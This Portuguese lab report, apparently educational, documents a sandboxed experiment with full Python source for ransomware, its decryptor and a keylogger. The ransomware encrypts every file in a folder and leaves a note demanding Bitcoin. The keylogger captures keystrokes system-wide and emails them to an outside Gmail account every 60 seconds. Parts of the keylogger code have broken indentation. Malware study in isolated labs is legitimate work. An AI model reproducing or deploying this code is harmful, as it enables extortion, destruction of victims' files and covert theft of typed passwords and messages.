# 🧪 Ambiente de Laboratório Controlado (Sandbox)

Para garantir a segurança operacional e a integridade do sistema operacional hospedeiro (Host), todos os experimentos e simulações foram realizados em um ambiente virtualizado dedicado e isolado.

### ⚙️ Especificações Técnicas
* **Hipervisor:** Oracle VirtualBox
* **Sistema Operacional (Guest):** Xubuntu Linux (distribuição leve com ambiente gráfico XFCE)
* **Ambiente de Execução:** Python 3 em ambiente virtual isolado (`venv`)

![Ambiente de Laboratório Xubuntu](images/image1.png)

### 🔒 Medidas de Segurança e Contenção
1. **Criação de Snapshots (Instantâneos):** Foi gerado um snapshot limpo (`Snapshot 1`) antes de qualquer execução de código. Isso garante a restauração imediata do estado original do sistema caso ocorra corrupção ou perda de arquivos de teste.
2. **Isolamento de Diretórios:** A execução dos scripts foi delimitada a pastas de teste específicas, prevenindo qualquer alteração em arquivos do sistema operacional.
3. **Isolamento do Sistema Principal:** Pastas compartilhadas com a máquina física foram desativadas durante os testes de manipulação de arquivos.

# Ransomware

## Código que criptografa

```python
from cryptography.fernet import Fernet
import os

def gerar_chave():
    chave = Fernet.generate_key()
    with open('chave.key', 'wb') as chave_file:
        chave_file.write(chave)

def carregar_chave():
    with open('chave.key', 'rb') as chave_file:
        chave = chave_file.read()
    return chave

def criptografar_arquivo(arquivo, chave):    
    f = Fernet(chave)
    with open(arquivo, 'rb') as file:
        dados = file.read()
    
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, 'wb') as file:
        file.write(dados_encriptados)

def encontrar_arquivos_diretorio(diretorio):
    resultado = []    
    for raiz, _, arquivos in os.walk(diretorio):       
        for nome_arquivo in arquivos:            
            if nome_arquivo != 'chave.key' and nome_arquivo != 'ransomware.py':
                caminho_completo=os.path.join(raiz, nome_arquivo)
                resultado.append(caminho_completo)
    return resultado

def criar_mensagem_resgate():
    with open('leiaisso.txt', 'w') as file:
        file.write(
            'Seus arquivos foram criptografados. '
            'Envie um bitcoin para o endereço x. '
            'Envie o comprovante. '
            'Enviaremos a chave para você recuperar seus dados.'
        )

def main():    
    gerar_chave()   
    chave = carregar_chave()
    arquivos = encontrar_arquivos_diretorio('testfiles')
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)

    criar_mensagem_resgate()
    print('Ransomware executado. Arquivos criptografados.')

if __name__ == '__main__':
    main()
```
Este script simula o ciclo de execução de um **ransomware com criptografia simétrica** no diretório de testes (`testfiles`).

De forma resumida, ele executa 4 etapas principais:

1. **Geração da Chave (`gerar_chave` / `carregar_chave`):**
* Cria uma chave criptográfica simétrica segura através da biblioteca `Fernet` e a salva localmente no arquivo binário `chave.key`.


2. **Mapeamento de Alvos (`encontrar_arquivos_diretorio`):**
* Realiza uma busca recursiva (`os.walk`) dentro da pasta `testfiles` para encontrar todos os arquivos que serão atacados, filtrando e ignorando os arquivos do próprio script e a chave.


3. **Cifragem e Sobrescrita (`criptografar_arquivo`):**
* Abre cada arquivo em modo binário (`"rb"`), criptografa seus bytes originais usando o algoritmo do Fernet (AES-128-CBC + HMAC-SHA256) e sobrescreve o arquivo original (`"wb"`) com os dados cifrados, tornando-o ilegível.


4. **Nota de Resgate (`criar_mensagem_resgate`):**
* Cria o arquivo de texto `leiaisso.txt` com a mensagem de extorsão, instruindo a vítima a enviar Bitcoin para recuperar o acesso aos arquivos.

## Código que descriptografa

```python
from cryptography.fernet import Fernet
import os

def descriptografar_arquivo(arquivo,chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontrar_arquivos_diretorio(diretorio):
    resultado = []    
    for raiz, _, arquivos in os.walk(diretorio):       
        for nome_arquivo in arquivos:            
            if nome_arquivo != 'chave.key' and nome_arquivo != 'ransomware.py':
                caminho_completo=os.path.join(raiz, nome_arquivo)
                resultado.append(caminho_completo)
    return resultado

def carregar_chave():
    with open('chave.key', 'rb') as chave_file:
        chave = chave_file.read()
    return chave

def main():    
    chave = carregar_chave()
    arquivos = encontrar_arquivos_diretorio('testfiles')
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print('Revelando dados.')

if __name__ == '__main__':
    main()
```
Este script executa o **processo inverso de restauração dos dados (descriptografia)**, simulando a recuperação dos arquivos após a obtenção da chave simétrica.

De forma resumida, ele atua em 3 etapas:

1. **Recuperação da Chave (`carregar_chave`):**
* Lê os bytes da chave simétrica armazenada no arquivo `chave.key` em modo binário (`"rb"`).


2. **Varredura dos Arquivos Cifrados (`encontrar_arquivos_diretorio`):**
* Percorre a pasta `testfiles` usando `os.walk` para listar os arquivos que precisam ser recuperados, ignorando arquivos de script e a chave.


3. **Decifração e Restauração (`descriptografar_arquivo`):**
* Lê os bytes cifrados de cada arquivo (`"rb"`).
* Utiliza o método `f.decrypt(dados)` do `Fernet`, que valida a autenticidade dos dados (via HMAC) e reverte a criptografia AES para o texto original (*plaintext*).
* Sobrescreve o arquivo com os dados legíveis originais (`"wb"`), concluindo o ciclo de recuperação.

## Resultados

### Antes da Execução

![Ambiente de Laboratório Xubuntu](images/image2.png)
![Ambiente de Laboratório Xubuntu](images/image3.png)
![Ambiente de Laboratório Xubuntu](images/image4.png)

Esses três arquivos simulados representam dados corporativos sensíveis comumente visados em ataques de ransomware:

- documento1.txt (Dados Financeiros): Simula relatórios e saldos confidenciais. O sequestro desse tipo de dado compromete o fluxo de caixa e a operação financeira da empresa.

- senhas.txt (Credenciais de Acesso): Simula credenciais administrativas de servidores. O bloqueio ou vazamento desses dados pode paralisar a infraestrutura de TI.

- nota.txt (Propriedade Intelectual / Estratégia): Simula atas de reunião e planos estratégicos confidenciais da diretoria.

## Após Execução do Ransomware
As capturas de tela comprovam a execução bem-sucedida da simulação de cifragem. Elas registram três resultados principais:

![Ambiente de Laboratório Xubuntu](images/image5.png)
![Ambiente de Laboratório Xubuntu](images/image6.png)
![Ambiente de Laboratório Xubuntu](images/image7.png)
![Ambiente de Laboratório Xubuntu](images/image8.png)
![Ambiente de Laboratório Xubuntu](images/image9.png)


1. **Cifragem dos Arquivos-Alvo (*Ciphertext*):**
* Os arquivos `documento1.txt`, `senhas.txt` e `nota.txt` tiveram seus dados originais completamente sobrescritos pelo token criptográfico do Fernet (identificado pelo cabeçalho padrão `gAAAAA...`). O conteúdo agora está ilegível.


2. **Geração e Persistência da Chave (`chave.key`):**
* O arquivo `chave.key` foi gerado na raiz da pasta contendo a chave simétrica de 256 bits codificada em Base64 (`Ug0WdIaY...`). Essa chave é o único meio matemático de reverter os arquivos ao estado original.


3. **Nota de Resgate (*Ransom Note* - `leiaisso.txt`):**
* O arquivo `leiaisso.txt` foi criado automaticamente, contendo as instruções de extorsão e cobrança em criptomoeda para a entrega da chave de recuperação.

## Código Execultados
![Ambiente de Laboratório Xubuntu](images/image10.png)

Esta captura de tela registra a **execução e validação dos dois scripts no terminal** do Xubuntu:

1. **Execução do Ransomware (`python3 ./ransomware.py`):**
* Dispara a rotina de varredura, geração da chave e cifragem dos arquivos na pasta `testfiles`, confirmada pela saída: `Ransomware executado. Arquivos criptografados.`


2. **Execução da Recuperação (`python3 ./recuperar_dados.py`):**
* Dispara a rotina de descriptografia utilizando a chave armazenada, restaurando os arquivos originais e emitindo a mensagem: `Revelando dados.`


## Após Execução da Recuperação de Dados

![Ambiente de Laboratório Xubuntu](images/image11.png)
![Ambiente de Laboratório Xubuntu](images/image12.png)
![Ambiente de Laboratório Xubuntu](images/image13.png)


Essas três capturas de tela comprovam a **restauração completa e a integridade dos dados** após a execução do script `recuperar_dados.py`:

1. **`senhas.txt` Restaurado:** O texto com as credenciais do servidor voltou a ser perfeitamente legível (`Lista de senhas do servidor: admin / 123456`).
2. **`documento1.txt` Restaurado:** O saldo e o relatório financeiro confidencial foram recuperados sem perda de caracteres (`Saldo R$ 50.000`).
3. **`nota.txt` Restaurado:** A ata de reunião estratégica retornou ao texto original (`Notas de reuniao da diretoria sobre expansao da empresa`).

# Keylogger

## Código

```python
from pynput import keyboard

import smtplib

from email.mime.text import MIMEText

from threading import Timer


EMAIL_ORIGEM = ""

EMAIL_DESTINO= ""

SENHA_EMAIL = ""


log = ""


def enviar_email():

    global log
    
    if log:
    
    print(log)
    
    conteudo_atual = log
    
    log = ""
    

    msg = MIMEText(conteudo_atual)
    
    msg['SUBJECT'] = "Dados capturados pelo keylogger"
    
    msg['From'] = EMAIL_ORIGEM
    
    msg['To'] = EMAIL_DESTINO
    
    try:
    
        server = smtplib.SMTP("smtp.gmail.com", 587)
        
        server.starttls()
        
        server.login(EMAIL_ORIGEM, SENHA_EMAIL)
        
        server.send_message(msg)
        
        server.quit()
    
    except Exception as e:
    
    print(f"Erro ao enviar e-mail: {e}")
    
    Timer(60, enviar_email).start()


def on_press(key):

    global log
    
    try:
    
    log += key.char
    
    except AttributeError:
    
    if key == keyboard.Key.space:
    
    log += " "
    
    elif key == keyboard.Key.enter:
    
    log += "\n"
    
    elif key == keyboard.Key.backspace:
    
    log += "[<]"
    
    else:
    
    pass


with keyboard.Listener(on_press=on_press) as listener:

    # Agenda o primeiro envio para daqui a 60 segundos (APENAS UMA VEZ)

    Timer(60, enviar_email).start()
    
    listener.join() 

```
Este script implementa a prova de conceito de um **Keylogger com Exfiltração Remota Periódica via E-mail (SMTP)**.

De forma resumida, ele opera em 4 etapas:

1. **Interceptação Global de Teclas (`on_press` com `pynput`):**
* Registra um gancho (*hook*) global no sistema operacional para capturar eventos de digitação em tempo real.
* Separa caracteres alfanuméricos (`key.char`) de teclas especiais (espaço, quebra de linha e backspace formatado como `[<]`), ignorando teclas modificadoras (como Shift e Ctrl) para sanitizar o log e reduzir ruído.


2. **Gerenciamento de Buffer em Memória (`log`):**
* Acumula a sequência de digitação temporariamente na memória RAM, evitando operações frequentes de escrita em disco e limpando o buffer logo após cada envio.


3. **Exfiltração de Dados via SMTP/TLS (`enviar_email`):**
* Formata os dados capturados como mensagem de texto no padrão MIME (`MIMEText`).
* Conecta-se ao servidor de e-mail na porta segura **587** com criptografia de transporte **STARTTLS**, autentica via credenciais de aplicativo e transmite o relatório de captura.


4. **Temporização Assíncrona e Recorrente (`threading.Timer`):**
* Agenda o envio automático dos dados em lotes a cada **60 segundos** de forma assíncrona, mantendo o monitoramento ativo em segundo plano sem travar a thread principal de escuta.


## Execução do Código

![Ambiente de Laboratório Xubuntu](images/image14.png)
![Ambiente de Laboratório Xubuntu](images/image15.png)

Essas duas capturas de tela comprovam o funcionamento de todo o ciclo de **captura e exfiltração remota de dados**:

---

### 1. Interceptação Local e Bufferização (Imagem do Terminal/VS Code)

* **Captura Global:** O script interceptou em tempo real as frases digitadas no editor de texto (`Bom dia`, `Como voce esta.`, `Dia 16/08/2026`, `Projeto de pesquisa`).
* **Tratamento de Teclas Especiais:** Evidencia o funcionamento da lógica de tratamento de exceções, registrando correções e toques na tecla *Backspace* formatados como `[<]` (ex.: `Como voc"e[<] [<]e[<]e est[a[<] [<]a.`).
* **Ciclo do Buffer:** O terminal imprime o conteúdo acumulado a cada 60 segundos antes de despachá-lo e esvaziar a variável de memória.

---

### 2. Exfiltração Remota Automatizada (Imagem da Caixa de Entrada do Gmail)

* **Disparo Periódico:** A caixa de entrada recebeu quatro mensagens sequenciais enviadas a cada minuto (11:21, 11:23, 11:24 e 11:25).
* **Integridade dos Dados Exfiltrados:** Cada e-mail recebido com o assunto *"Dados capturados pelo keylogger"* contém exatamente o lote de texto digitado no respectivo intervalo de tempo, sem duplicidade de dados anteriores.

